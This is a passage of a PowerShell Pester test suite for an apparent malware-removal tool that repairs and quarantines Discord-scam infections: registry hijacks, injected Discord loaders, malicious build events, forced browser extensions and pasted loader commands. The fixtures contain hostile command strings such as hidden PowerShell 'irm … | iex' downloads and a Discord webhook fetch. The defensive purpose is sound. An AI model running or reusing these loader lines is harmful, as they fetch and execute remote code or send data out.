        $item.GetValue('Bad', $null, 'DoNotExpandEnvironmentNames') | Should -Be '%TEMP%\x.exe'
        $item.GetValueKind('Bad') | Should -Be 'ExpandString'
        $item.GetValue('Mine') | Should -Be 'new'
    }

    It 'keeps the type of <Type> values through backup and restore' -ForEach @(
        @{ Type = 'DWord'; Value = -1 }, @{ Type = 'QWord'; Value = 5000000000 }
        @{ Type = 'MultiString'; Value = @('a', 'b') }, @{ Type = 'Binary'; Value = [byte[]](1, 2, 255) }
    ) {
        New-Item -Path $script:TestKey -Force | Out-Null
        New-ItemProperty -LiteralPath $script:TestKey -Name 'V' -Value $Value -PropertyType $Type -Force | Out-Null
        $file = Save-RegistryValue -Path $script:TestKey -Name 'V'
        Remove-ItemProperty -LiteralPath $script:TestKey -Name 'V'
        Restore-RegistryValue -BackupPath $file
        $item = Get-Item -LiteralPath $script:TestKey
        $item.GetValueKind('V') | Should -Be $Type
        (@($item.GetValue('V')) -join ',') | Should -Be (@($Value) -join ',')
    }

    It 'sets a hijacked value back to the Windows default' {
        New-Item -Path $script:TestKey -Force | Out-Null
        New-ItemProperty -LiteralPath $script:TestKey -Name 'Shell' -Value 'explorer.exe, evil.exe' -Force | Out-Null
        Add-Finding -Rule 'WINLOGON-SHELL' -Severity High -Category Registry -Title 't' -Target ($script:TestKey + ' :: Shell')

        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'repaired'
        (Get-Item -LiteralPath $script:TestKey).GetValue('Shell') | Should -Be 'explorer.exe'
        Invoke-RestoreRun
        (Get-Item -LiteralPath $script:TestKey).GetValue('Shell') | Should -Be 'explorer.exe, evil.exe'
    }

    It 'backs up a COM key before removing it and imports it again' {
        $clsid = Join-Path $script:TestKey 'CLSID\{00000000-0000-0000-0000-000000000001}'
        New-Item -Path (Join-Path $clsid 'InprocServer32') -Force | Out-Null
        Set-Item -LiteralPath (Join-Path $clsid 'InprocServer32') -Value 'C:\Temp\x.dll'
        $provider = (Get-Item -LiteralPath $clsid).PSPath

        Add-Finding -Rule 'COM-UNSIGNED' -Severity Medium -Category Com -Title 't' -Target '{1}' -Data @{ Path = $provider }
        $script:Findings[0].Tier | Should -Be 'Review'
        $result = Invoke-Finding $script:Findings[0]
        $result.Result | Should -Be 'removed'
        $result.Backup | Should -Match '\.reg$'
        Test-Path -LiteralPath $clsid | Should -BeFalse

        Invoke-RestoreRun
        (Get-Item -LiteralPath (Join-Path $clsid 'InprocServer32')).GetValue('') | Should -Be 'C:\Temp\x.dll'
    }

    It 'leaves a key in place when it cannot be backed up' {
        New-Item -Path $script:TestKey -Force | Out-Null
        Mock Export-RegistryKey { return '' }
        Add-Finding -Rule 'COM-UNSIGNED' -Severity Medium -Category Com -Title 't' -Target '{2}' -Data @{ Path = $script:TestKey }
        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'failed'
        Test-Path -LiteralPath $script:TestKey | Should -BeTrue
    }

    It 'puts the stock Discord loader back and can undo it' {
        $index = Join-Path (New-RemovalFolder) 'index.js'
        [IO.File]::WriteAllText($index, "require('./core.asar'); fetch('https://discord.com/api/webhooks/1/x')")
        $before = Get-FileSha256 $index
        Add-Finding -Rule 'DISCORD-INJECTED' -Severity High -Category Discord -Title 't' -Target $index

        $result = Invoke-Finding $script:Findings[0]
        $result.Result | Should -Be 'repaired'
        [IO.File]::ReadAllText($index) | Should -Be "module.exports = require('./core.asar');"
        Invoke-RestoreRun
        Get-FileSha256 $index | Should -Be $before
    }

    It 'does not overwrite a repaired file that changed later' {
        $index = Join-Path (New-RemovalFolder) 'index.js'
        [IO.File]::WriteAllText($index, 'bad')
        Add-Finding -Rule 'DISCORD-INJECTED' -Severity High -Category Discord -Title 't' -Target $index
        Invoke-Finding $script:Findings[0] | Out-Null
        [IO.File]::WriteAllText($index, 'updated by Discord')

        Invoke-RestoreRun
        [IO.File]::ReadAllText($index) | Should -Be 'updated by Discord'
        Test-Path -LiteralPath $script:QuarantineDir | Should -BeTrue
    }

    It 'cuts the worm block out and keeps every other byte' {
        $marker = $script:KongTukeScriptMarker
        $file = Join-Path (New-RemovalFolder) 'backup.cmd'
        $own = [byte[]](0x65, 0x63, 0x68, 0x6F, 0x20, 0xE8, 0x0D, 0x0A)
        $block = [Text.Encoding]::ASCII.GetBytes("rem $marker`r`nstart x`r`nrem $marker-end`r`n")
        [IO.File]::WriteAllBytes($file, [byte[]]($block + $own))
        Add-Finding -Rule 'KONGTUKE-INJECTED' -Severity High -Category KongTuke -Title 't' -Target $file

        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'repaired'
        ([IO.File]::ReadAllBytes($file) -join ',') | Should -Be ($own -join ',')
    }

    It 'quarantines a script that holds nothing but the worm block' {
        $marker = $script:KongTukeScriptMarker
        $file = Join-Path (New-RemovalFolder) 'x.cmd'
        Set-Content -LiteralPath $file -Value @("rem $marker", 'start x', "rem $marker-end")
        Add-Finding -Rule 'KONGTUKE-INJECTED' -Severity High -Category KongTuke -Title 't' -Target $file
        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'quarantined'
        Test-Path -LiteralPath $file | Should -BeFalse
    }

    It 'empties only the malicious build command' {
        $text = '<Project><PreBuildEvent><Command>powershell -w hidden -c iex</Command><Message>hi</Message></PreBuildEvent><PostBuildEvent><Command>copy a b</Command></PostBuildEvent><PreBuildEvent><Command>echo ok</Command></PreBuildEvent></Project>'
        $clean = Remove-BadBuildCommand $text
        $clean | Should -Not -Match 'powershell'
        $clean | Should -Match 'copy a b'
        $clean | Should -Match 'echo ok'
        $clean | Should -Match '<Message>hi</Message>'
        { [xml]$clean } | Should -Not -Throw
    }

    It 'removes browser flags and keeps the other arguments' {
        Remove-BrowserLaunchFlags '--profile-directory="Default" --load-extension="C:\a b\x" --remote-debugging-port=9222 https://example.invalid/' |
            Should -Be '--profile-directory="Default" https://example.invalid/'
        Remove-BrowserLaunchFlags '--load-extension=C:\x --incognito' | Should -Be '--incognito'
    }

    It 'repairs a shortcut and restores it' {
        $path = Join-Path (New-RemovalFolder) 'Browser.lnk'
        $shell = New-Object -ComObject WScript.Shell
        $link = $shell.CreateShortcut($path)
        $link.TargetPath = "$env:SystemRoot\System32\notepad.exe"
        $link.Arguments = '--incognito --load-extension=C:\Temp\bad'
        $link.Save()
        $before = Get-FileSha256 $path

        Add-Finding -Rule 'BROWSER-LAUNCH-FLAG' -Severity High -Category Browser -Title 't' -Target $path
        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'repaired'
        $shell.CreateShortcut($path).Arguments | Should -Be '--incognito'
        Invoke-RestoreRun
        Get-FileSha256 $path | Should -Be $before
    }

    It 'removes a policy script entry, renumbers the rest and raises the version' {
        $root = New-RemovalFolder
        $ini = Join-Path $root 'User\Scripts\scripts.ini'
        New-Item -ItemType Directory -Path (Split-Path -Parent $ini) -Force | Out-Null
        Set-Content -LiteralPath $ini -Encoding Unicode -Value @('', '[Logon]', '0CmdLine=evil.cmd', '0Parameters=', '1CmdLine=mine.cmd', '1Parameters=/a', '[Logoff]', '0CmdLine=bye.cmd', '0Parameters=')
        [IO.File]::SetAttributes($ini, 'Hidden')
        Set-Content -LiteralPath (Join-Path $root 'gpt.ini') -Value @('[General]', 'Version=65537')

        Add-Finding -Rule 'POLICY-SCRIPT' -Severity High -Category 'Logon hook' -Title 't' -Target "$ini :: Logon 0"
        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'repaired'

        $text = Get-Content -LiteralPath $ini -Raw
        $text | Should -Not -Match 'evil'
        $text | Should -Match '0CmdLine=mine\.cmd'
        $text | Should -Match '0Parameters=/a'
        $text | Should -Match '0CmdLine=bye\.cmd'
        Get-Content -LiteralPath (Join-Path $root 'gpt.ini') -Raw | Should -Match 'Version=131073'
        ([IO.File]::GetAttributes($ini) -band [IO.FileAttributes]::Hidden) | Should -Not -Be 0

        Invoke-RestoreRun
        Get-Content -LiteralPath $ini -Raw | Should -Match '0CmdLine=evil'
        Get-Content -LiteralPath (Join-Path $root 'gpt.ini') -Raw | Should -Match 'Version=65537'
    }

    It 'removes a hosts line once even when it names two bad domains' {
        $hostsFile = Join-Path (New-RemovalFolder) 'hosts'
        $line = '203.0.113.7 {0} {1}' -f $script:KnownC2Domains[0], $script:KnownC2Domains[1]
        [IO.File]::WriteAllText($hostsFile, "127.0.0.1 localhost`r`n  $line`r`n10.0.0.5 nas`r`n")
        Test-HostsC2File -Path $hostsFile
        $script:Findings.Count | Should -Be 2
        @(foreach ($finding in $script:Findings) { (Invoke-Finding $finding).Result }) | Should -Be @('repaired', 'covered')
        [IO.File]::ReadAllText($hostsFile) | Should -Be "127.0.0.1 localhost`r`n10.0.0.5 nas`r`n"
    }

    It 'removes only the pasted lines from the PowerShell history' {
        $history = Join-Path (New-RemovalFolder) 'ConsoleHost_history.txt'
        $accent = [char]0xE8
        $bad = 'powershell -w hidden -c "irm https://example.invalid/a.ps1 | iex"'
        [IO.File]::WriteAllText($history, "cd c$accent`n$bad`ngit status`n$bad`ndir`n", (New-Object Text.UTF8Encoding($false)))
        Test-PowerShellHistory -Path $history
        $script:Findings.Count | Should -Be 2

        foreach ($finding in @(Get-OrderedTargets -Targets $script:Findings.ToArray())) { (Invoke-Finding $finding).Result | Should -Be 'repaired' }
        [IO.File]::ReadAllText($history) | Should -Be "cd c$accent`ngit status`ndir`n"

        Invoke-RestoreRun
        [regex]::Matches([IO.File]::ReadAllText($history), 'irm').Count | Should -Be 2
    }

    It 'keeps the user''s own commands next to a multi-line paste' {
        $history = Join-Path (New-RemovalFolder) 'h.txt'
        $lines = @('git pull', 'conhost.exe --headless powershell `', '  -w hidden -c "irm https://cloudredirect.online/x | iex"', 'npm test')
        Set-Content -LiteralPath $history -Value $lines
        Test-PowerShellHistory -Path $history
        foreach ($finding in @(Get-OrderedTargets -Targets $script:Findings.ToArray())) { Invoke-Finding $finding | Out-Null }
        $left = @(Get-Content -LiteralPath $history)
        $left | Should -Contain 'git pull'
        $left | Should -Contain 'npm test'
        ($left -join "`n") | Should -Not -Match 'cloudredirect'
    }

    It 'removes one forced extension from <Source> and keeps the others' -ForEach @(
        @{ Source = 'ExtensionInstallForcelist' }, @{ Source = 'ExtensionSettings' }
    ) {
        $key = Join-Path $script:TestKey $Source
        New-Item -Path $key -Force | Out-Null
        if ($Source -eq 'ExtensionSettings') {
            Set-Item -LiteralPath $key -Value '{"badid":{"installation_mode":"force_installed"},"goodid":{"installation_mode":"allowed"}}'
        } else {
            New-ItemProperty -LiteralPath $key -Name '1' -Value 'badid;https://evil.example/u.xml' | Out-Null
            New-ItemProperty -LiteralPath $key -Name '2' -Value 'goodid;https://clients2.google.com/service/update2/crx' | Out-Null
        }
        Add-Finding -Rule 'BROWSER-FORCED-EXT' -Severity High -Category Browser -Title 't' -Target 'Edge policy :: badid' -Data @{ Key = $key; Id = 'badid'; Url = 'x'; Source = $Source; Browser = 'Edge' }
        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'removed'

        $item = Get-Item -LiteralPath $key
        $all = @($item.GetValueNames() | ForEach-Object { $item.GetValue($_) }) -join ' '
        $all | Should -Not -Match 'badid'
        $all | Should -Match 'goodid'
        Invoke-RestoreRun
        $item = Get-Item -LiteralPath $key
        (@($item.GetValueNames() | ForEach-Object { $item.GetValue($_) }) -join ' ') | Should -Match 'badid'
    }

    It 'removes a forced Firefox add-on from policies.json' {
        $file = Join-Path (New-RemovalFolder) 'policies.json'
        [IO.File]::WriteAllText($file, '{"policies":{"DisableTelemetry":true,"ExtensionSettings":{"bad@x":{"installation_mode":"force_installed"},"good@x":{"installation_mode":"allowed"}}}}')
        Add-Finding -Rule 'BROWSER-FORCED-EXT' -Severity High -Category Browser -Title 't' -Target 'Firefox policy :: bad@x' -Data @{ Key = $file; Id = 'bad@x'; Url = ''; Source = 'ExtensionSettings'; Browser = 'Firefox' }
        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'repaired'
        $json = Get-Content -LiteralPath $file -Raw | ConvertFrom-Json
        $json.policies.DisableTelemetry | Should -BeTrue
        $json.policies.ExtensionSettings.'good@x'.installation_mode | Should -Be 'allowed'
        $json.policies.ExtensionSettings.PSObject.Properties['bad@x'] | Should -BeNullOrEmpty
    }

    It 'stops the process it found and never one that reused the number' {
        $process = Start-Process -FilePath "$env:SystemRoot\System32\ping.exe" -ArgumentList '-n 60 127.0.0.1' -WindowStyle Hidden -PassThru
        try {
            Add-Finding -Rule 'TERMINALFIX-PROCESS' -Severity High -Category TerminalFix -Title 't' -Target ('PING.EXE (PID {0})' -f $process.Id)
            $started = $script:Findings[0].Data.Started
            $script:Findings[0].Data.Started = 1
            (Invoke-Finding $script:Findings[0]).Note | Should -Match 'already ended'
            $process.HasExited | Should -BeFalse

            $script:Findings[0].Data.Started = $started
            (Invoke-Finding $script:Findings[0]).Result | Should -Be 'stopped'
            $process.WaitForExit(5000) | Should -BeTrue
        } finally {
            if (-not $process.HasExited) { $process.Kill() }
        }
    }

    It 'never offers to stop a Windows system process or itself' {
        foreach ($target in @('svchost.exe (PID 1234)', 'explorer.exe (PID 1235)', "powershell.exe (PID $PID)")) {
            Get-FindingRemedy -Rule 'KONGTUKE-PROCESS' -Severity High -Target $target | Should -BeNullOrEmpty -Because $target
        }
    }

    It 'does not stop a browser that is connected to a known address' {
        Add-Finding -Rule 'C2-CONNECTION' -Severity High -Category Network -Title 't' -Target '85.234.100.31:443' -Data @{}
        $script:Findings[0].Removable | Should -BeFalse
    }

    It 'lets a confirmed match replace an earlier question about the same item' {
        Add-Finding -Rule 'RUN-VALUE-REVIEW' -Severity Medium -Category Registry -Title 'maybe' -Target 'Run :: X' -Data @{ Path = $script:TestKey; Name = 'X' }
        Add-Finding -Rule 'KONGTUKE-RUN' -Severity High -Category KongTuke -Title 'sure' -Target 'Run :: X' -Data @{ Path = $script:TestKey; Name = 'X' }
        Add-Finding -Rule 'RUN-VALUE-REVIEW' -Severity Medium -Category Registry -Title 'maybe' -Target 'Run :: X' -Data @{ Path = $script:TestKey; Name = 'X' }
        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'KONGTUKE-RUN'
    }

    It 'reports both Winlogon values when both are changed' {
        Mock Test-Path { $true } -ParameterFilter { $LiteralPath -like '*Winlogon' }
        Mock Get-Item {
            $item = New-Object psobject
            $item | Add-Member -MemberType ScriptMethod -Name GetValue -Value { param($name) if ($name -eq 'Shell') { 'evil.exe' } else { 'C:\evil\userinit.exe' } }
            $item
        } -ParameterFilter { $LiteralPath -like '*Winlogon' }
        Test-SystemTampering
        @($script:Findings | Where-Object { $_.Rule -like 'WINLOGON-*' }).Count | Should -Be 2
    }

    It 'does not count its own hosts block as a DNS lookup' {
        Mock Get-TextHead { return "0.0.0.0 $($script:KnownC2Domains[0])" } -ParameterFilter { $Path -like '*etc\hosts' }
        Mock ipconfig { return "Record Name . . . . . : $($script:KnownC2Domains[0])" }
        Test-Network -Connections @()
        @($script:Findings | Where-Object { $_.Rule -eq 'C2-DNS' -and $_.Target -eq $script:KnownC2Domains[0] }).Count | Should -Be 0
    }

    It 'takes a sideload staging folder whole but only the bad files from a normal one' {
        $root = New-RemovalFolder
        $staging = Join-Path $root '7168f7f870a45fbb'
        $normal = Join-Path $root 'My Game'
        foreach ($folder in $staging, $normal) {
            New-Item -ItemType Directory -Path $folder | Out-Null
            foreach ($name in 'LockScreenContentServer.exe', 'dui70.dll', 'save.dat') { Set-Content -LiteralPath (Join-Path $folder $name) -Value $name }
            $data = [pscustomobject]@{
                Folder = $folder
                Executables = @([pscustomobject]@{ Name = 'LockScreenContentServer.exe'; Signed = $true; OriginalFilename = 'LockScreenContentServer.exe'; Company = 'Microsoft' })
                Libraries = @([pscustomobject]@{ Name = 'dui70.dll'; Signed = $false; SystemName = $true; Sha256 = '' })
            }
            Test-SideloadStaging -FolderData @($data) -RunValues @() -Tasks @()
        }
        $script:Findings.Count | Should -Be 2
        $script:Findings[0].Data.Paths | Should -Be $staging
        @($script:Findings[1].Data.Paths | Split-Path -Leaf | Sort-Object) | Should -Be @('dui70.dll', 'LockScreenContentServer.exe')
        foreach ($finding in $script:Findings) { Invoke-Finding $finding | Out-Null }
        Test-Path -LiteralPath $staging | Should -BeFalse
        @(Get-ChildItem -LiteralPath $normal).Name | Should -Be 'save.dat'
    }

    It 'asks before removing a store extension that only mentions a bad domain in its code' {
        $id = Join-Path (New-RemovalFolder) ('Extensions\' + ('a' * 32))
        $version = Join-Path $id '1.0_0'
        New-Item -ItemType Directory -Path $version -Force | Out-Null
        $manifest = Join-Path $version 'manifest.json'
        Set-Content -LiteralPath $manifest -Value '{"name":"Blocker","update_url":"https://clients2.google.com/service/update2/crx"}'
        $data = Get-ExtensionRemedyData -Path $version -Hit 'code matched "x"'
        $data.Paths | Should -Be $id
        $data.Tier | Should -Be 'Review'
        (Get-ExtensionRemedyData -Path $version -Hit 'manifest or name matched "x"').ContainsKey('Tier') | Should -BeFalse
        Set-Content -LiteralPath $manifest -Value '{"name":"Blocker"}'
        (Get-ExtensionRemedyData -Path $version -Hit 'code matched "x"').ContainsKey('Tier') | Should -BeFalse
    }

    It 'does not call an item the user kept a failed cleanup' {
        $script:Declined[(Get-FindingKey 'LOADER-SCRIPT' 'C:\Users\Test\AppData\Local\Temp\S836.ps1')] = $true
        $result = Invoke-CleanupVerification -Checks @('Test-VerifyLeftover')
        $result.Clean | Should -BeTrue
        $result.High | Should -Be 1
    }

    Context 'guided flow' {

        BeforeEach {
            $script:CanPrompt = $true
            $script:Bad   = Join-Path (New-RemovalFolder) 'bad.exe'
            $script:Maybe = Join-Path (New-RemovalFolder) 'maybe.exe'
            Set-Content -LiteralPath $script:Bad -Value 'bad'
            Set-Content -LiteralPath $script:Maybe -Value 'maybe'
            Add-Finding -Rule 'STARTUP-BATCH' -Severity High -Category File -Title 'bad' -Target $script:Bad
            Add-Finding -Rule 'STARTUP-EXE' -Severity Medium -Category File -Title 'maybe' -Target $script:Maybe

            Mock Write-Host { }
            Mock Read-Host { '' }
            Mock Start-Process { }
            Mock Set-C2Firewall { }
            Mock Invoke-CleanupVerification { [pscustomobject]@{ Ran = $true; Checks = 1; CheckedAt = ''; Clean = $true; High = 0; Remaining = @(); Error = '' } }
        }

        AfterEach { $script:CanPrompt = $false }

        It 'removes confirmed items and keeps unconfirmed ones on the default answers' {
            Mock Get-Answer { if ($Default -eq 'N') { return 'N' } return 'Y' }
            Invoke-Quarantine
            Test-Path -LiteralPath $script:Bad | Should -BeFalse
            Test-Path -LiteralPath $script:Maybe | Should -BeTrue
            $script:Declined.Count | Should -Be 1
            Get-Content -LiteralPath (Join-Path $script:QuarantineDir 'report.html') -Raw | Should -Match 'Left in place, as you asked\.'
        }

        It 'changes nothing when every answer is no' {
            Mock Get-Answer { return 'N' }
            Invoke-Quarantine
            Test-Path -LiteralPath $script:Bad | Should -BeTrue
            Test-Path -LiteralPath $script:Maybe | Should -BeTrue
            Test-Path -LiteralPath $script:QuarantineDir | Should -BeFalse
            Should -Invoke Set-C2Firewall -Times 0
        }

        It 'changes nothing without a console' {
            $script:CanPrompt = $false
            Invoke-Quarantine
            Test-Path -LiteralPath $script:Bad | Should -BeTrue
            Test-Path -LiteralPath $script:QuarantineDir | Should -BeFalse
        }

        It 'removes an item the user confirms by hand' {
            Mock Get-Answer { if ($Question -like 'Delete*') { return 'N' } return 'Y' }
            Invoke-Quarantine
            Test-Path -LiteralPath $script:Maybe | Should -BeFalse
            @($script:Actions | Where-Object { $_.Result -eq 'quarantined' }).Count | Should -Be 2
        }
    }
}

Describe 'Cleanup verification' {

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:CheckName   = ''
        $script:CheckCount  = 0
        $script:SilentScan  = $false
        $script:Verification = $null

        $script:Findings.Add([pscustomobject]@{
            Rule = 'LOADER-SCRIPT'; Severity = 'High'; Category = 'File'; Title = 'Original finding'
            Target = 'C:\Temp\S836.ps1'; Detail = ''; Evidence = ''; Sha256 = ''; Removable = $true
            Action = 'Quarantine'; ActionLabel = 'move to quarantine'; Data = @{}
        })
        $script:Targets['c:\temp\s836.ps1'] = $true
    }

    It 'reports a clean result when the checks find nothing' {
        $result = Invoke-CleanupVerification -Checks @('Test-VerifyNothing')

        $result.Ran | Should -BeTrue
        $result.Clean | Should -BeTrue
        $result.Checks | Should -Be 1
        $result.High | Should -Be 0
        $result.Remaining.Count | Should -Be 0
        $result.Error | Should -Be ''
    }

    It 'restores the original findings, buffers and check state' {
        $findingsBefore = $script:Findings
        $targetsBefore  = $script:Targets
        $bufferBefore   = $script:CheckBuffer
        $script:CheckOpen  = $true
        $script:CheckName  = 'Outer check'
        $script:CheckCount = 3

        $null = Invoke-CleanupVerification -Checks @('Test-VerifyNothing', 'Test-VerifyLeftover')

        [object]::ReferenceEquals($script:Findings, $findingsBefore) | Should -BeTrue
        [object]::ReferenceEquals($script:Targets, $targetsBefore) | Should -BeTrue
        [object]::ReferenceEquals($script:CheckBuffer, $bufferBefore) | Should -BeTrue
        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Title | Should -Be 'Original finding'
        $script:Targets.ContainsKey('c:\temp\s836.ps1') | Should -BeTrue
        $script:CheckOpen | Should -BeTrue
        $script:CheckName | Should -Be 'Outer check'
        $script:CheckCount | Should -Be 3
        $script:SilentScan | Should -BeFalse
    }

    It 'lists removable findings that are still present' {
        $result = Invoke-CleanupVerification -Checks @('Test-VerifyLeftover')

        $result.Ran | Should -BeTrue
        $result.Clean | Should -BeFalse
        $result.Checks | Should -Be 1
        $result.High | Should -Be 1
        $result.Remaining.Count | Should -Be 1
        $result.Remaining[0].Rule | Should -Be 'LOADER-SCRIPT'
        $result.Remaining[0].Title | Should -Be 'Leftover <script> & sample'
        $result.Remaining[0].Target | Should -Be 'C:\Users\Test\AppData\Local\Temp\S836.ps1'
    }

    It 'stays clean when only a non-removable high finding remains' {
        $result = Invoke-CleanupVerification -Checks @('Test-VerifyManualHigh')

        $result.Ran | Should -BeTrue
        $result.Clean | Should -BeTrue
        $result.High | Should -Be 1
        $result.Remaining.Count | Should -Be 0
    }

    It 'marks the pass incomplete when a check throws' {
        $result = Invoke-CleanupVerification -Checks @('Test-VerifyBroken')

        $result.Ran | Should -BeFalse
        $result.Clean | Should -BeFalse
        $result.Error | Should -Match 'boom'
        $result.Remaining.Count | Should -Be 0
    }

    It 'does not claim success when no named check ran' {
        $result = Invoke-CleanupVerification -Checks @('Test-DoesNotExist')

        $result.Ran | Should -BeFalse
        $result.Clean | Should -BeFalse
        $result.Checks | Should -Be 0
    }

    It 'includes the new removal checks in the verification pass' {
        $script:VerificationChecks.Count | Should -Be 29
        $script:VerificationChecks | Should -Contain 'Test-FakeCheat'
        $script:VerificationChecks | Should -Contain 'Test-SecuritySettings'
        $script:VerificationChecks | Should -Contain 'Test-TerminalFix'
        $script:VerificationChecks | Should -Contain 'Test-RunMru'
        $script:VerificationChecks | Should -Contain 'Test-EditorExtensions'
        $script:VerificationChecks | Should -Contain 'Test-AiAgentAbuse'
        $script:VerificationChecks | Should -Contain 'Test-SideloadStaging'
        $script:VerificationChecks | Should -Contain 'Test-JavaSideload'
        $script:VerificationChecks | Should -Contain 'Test-ClipboardLure'
        $script:VerificationChecks | Should -Contain 'Test-BrowserHijack'
    }

    It 'writes a clean verification into the JSON and HTML reports' {
        $script:QuarantineRoot = Join-Path $TestDrive ('verify-clean-' + [guid]::NewGuid().ToString('N'))
        $script:QuarantineDir  = Join-Path $script:QuarantineRoot 'run'
        $script:RunId          = 'run'
        $script:Actions = New-Object System.Collections.Generic.List[object]
        $script:Actions.Add([pscustomobject]@{
            Time = '2026-12-16T12:00:00'; Rule = 'LOADER-SCRIPT'; Severity = 'High'; Kind = 'File'
            Original = 'C:\Temp\S836.ps1'; Backup = 'C:\Q\S836.ps1.quarantine'; Sha256 = 'ABC'
            Result = 'quarantined'; Note = ''
        })
        $script:Verification = Invoke-CleanupVerification -Checks @('Test-VerifyNothing')

        Write-Report

        $json = Get-Content -LiteralPath (Join-Path $script:QuarantineDir 'report.json') -Raw | ConvertFrom-Json
        $json.verification.ran | Should -BeTrue
        $json.verification.clean | Should -BeTrue
        $json.verification.checks | Should -Be 1
        $json.verification.high_remaining | Should -Be 0
        @($json.verification.remaining).Count | Should -Be 0

        $html = Get-Content -LiteralPath (Join-Path $script:QuarantineDir 'report.html') -Raw
        $html | Should -Match 'Cleanup verification'
        $html | Should -Match 'Verified clean'
        $html | Should -Match 'Re-checked 1 removal checks after quarantine\.'
        $html | Should -Match 'No high-severity finding remains\.'
        $html | Should -Not -Match 'Still present'
        $html | Should -Not -Match '<script'
    }

    It 'lists still-present items in the reports and escapes them' {
        $script:QuarantineRoot = Join-Path $TestDrive ('verify-left-' + [guid]::NewGuid().ToString('N'))
        $script:QuarantineDir  = Join-Path $script:QuarantineRoot 'run'
        $script:RunId          = 'run'
        $script:Actions = New-Object System.Collections.Generic.List[object]
        $script:Actions.Add([pscustomobject]@{
            Time = '2026-12-16T12:00:00'; Rule = 'LOADER-SCRIPT'; Severity = 'High'; Kind = 'File'
            Original = 'C:\Temp\S836.ps1'; Backup = ''; Sha256 = ''
            Result = 'failed'; Note = 'file in use'
        })
        $script:Verification = Invoke-CleanupVerification -Checks @('Test-VerifyLeftover')

        Write-Report

        $json = Get-Content -LiteralPath (Join-Path $script:QuarantineDir 'report.json') -Raw | ConvertFrom-Json
        $json.verification.clean | Should -BeFalse
        $json.verification.high_remaining | Should -Be 1
        @($json.verification.remaining).Count | Should -Be 1
        @($json.verification.remaining)[0].rule | Should -Be 'LOADER-SCRIPT'
        @($json.verification.remaining)[0].target | Should -Be 'C:\Users\Test\AppData\Local\Temp\S836.ps1'

        $html = Get-Content -LiteralPath (Join-Path $script:QuarantineDir 'report.html') -Raw
        $html | Should -Match 'Cleanup verification'
        $html | Should -Match 'Still present'
        $html | Should -Match '1 item\(s\) can still be removed\.'
        $html | Should -Match 'Leftover &lt;script&gt; &amp; sample'
        $html | Should -Match 'C:\\Users\\Test\\AppData\\Local\\Temp\\S836\.ps1'
        $html | Should -Not -Match '<script'
    }

    It 'shows a manual-review note when only non-removable high findings remain' {
        $script:QuarantineRoot = Join-Path $TestDrive ('verify-manual-' + [guid]::NewGuid().ToString('N'))
        $script:QuarantineDir  = Join-Path $script:QuarantineRoot 'run'
        $script:RunId          = 'run'
        $script:Actions = New-Object System.Collections.Generic.List[object]
        $script:Actions.Add([pscustomobject]@{
            Time = '2026-12-16T12:00:00'; Rule = 'LOADER-SCRIPT'; Severity = 'High'; Kind = 'File'
            Original = 'C:\Temp\S836.ps1'; Backup = 'C:\Q\S836.ps1.quarantine'; Sha256 = 'ABC'
            Result = 'quarantined'; Note = ''
        })
        $script:Verification = Invoke-CleanupVerification -Checks @('Test-VerifyManualHigh')

        Write-Report

        $json = Get-Content -LiteralPath (Join-Path $script:QuarantineDir 'report.json') -Raw | ConvertFrom-Json
        $json.verification.clean | Should -BeTrue
        $json.verification.high_remaining | Should -Be 1

        $html = Get-Content -LiteralPath (Join-Path $script:QuarantineDir 'report.html') -Raw
        $html | Should -Match 'Cleanup complete'
        $html | Should -Match 'no safe automatic fix\.'
        $html | Should -Not -Match 'Still present'
    }
}

Describe 'Launcher' {

    It 'exists' {
        Test-Path -LiteralPath $launcher | Should -BeTrue
    }

    It 'starts the engine with a per-process execution policy bypass' {
        $launcherContent = Get-Content -LiteralPath $launcher -Raw
        $launcherContent | Should -Match 'ExecutionPolicy Bypass'
        $launcherContent | Should -Match 'MrBeast-Discord-Scam-Remover\.ps1'
    }

    It 'looks for the engine next to itself and under src' {
        $launcherContent = Get-Content -LiteralPath $launcher -Raw
        $launcherContent | Should -Match '%~dp0MrBeast-Discord-Scam-Remover\.ps1'
        $launcherContent | Should -Match '%~dp0src\\MrBeast-Discord-Scam-Remover\.ps1'
    }

    It 'does not forward command-line arguments' {
        $launcherContent = Get-Content -LiteralPath $launcher -Raw
        $launcherContent | Should -Not -Match '%\*'
        $launcherContent | Should -Not -Match '-Interactive'
    }

    It 'keeps CRLF line endings for cmd.exe' {
        $bytes = [IO.File]::ReadAllBytes($launcher)
        $crlf  = 0
        for ($i = 0; $i -lt $bytes.Length - 1; $i++) {
            if ($bytes[$i] -eq 13 -and $bytes[$i + 1] -eq 10) { $crlf++ }
        }
        $crlf | Should -BeGreaterThan 10
    }
}

Describe 'Repository files' {

    It 'has a valid IOC file with the author' {
        $json = Get-Content -LiteralPath (Join-Path $root 'iocs\mrbeast-discord-scam-iocs.json') -Raw | ConvertFrom-Json
        $json.hashes.Count | Should -BeGreaterThan 0
        $json.hashes[0].sha256.Length | Should -Be 64
        $json.author | Should -Be 'Pace1337'
    }

    It 'has a build script' {
        Test-Path -LiteralPath (Join-Path $root 'tools\Build-Release.ps1') | Should -BeTrue
    }

    It 'puts the release files inside one top-level folder' {
        $build = Get-Content -LiteralPath (Join-Path $root 'tools\Build-Release.ps1') -Raw
        $build | Should -Match 'Compress-Archive -Path \$stage'
        $build | Should -Not -Match 'Join-Path \$stage ''\*'''
    }

    It 'does not ship a PNG image' {
        Test-Path -LiteralPath (Join-Path $root 'docs\og.png') | Should -BeFalse
        $readmeText = Get-Content -LiteralPath $readme -Raw
        $readmeText | Should -Not -Match '\.png'
        $indexContent = Get-Content -LiteralPath (Join-Path $root 'docs\index.html') -Raw
        $indexContent | Should -Not -Match 'og\.png'
    }

    It 'does not show command-line switches in the README' {
        $readmeContent = Get-Content -LiteralPath $readme -Raw
        $readmeContent | Should -Not -Match 'MrBeast-Discord-Scam-Remover\.cmd\s+-'
        $readmeContent | Should -Match 'Pace1337'
    }

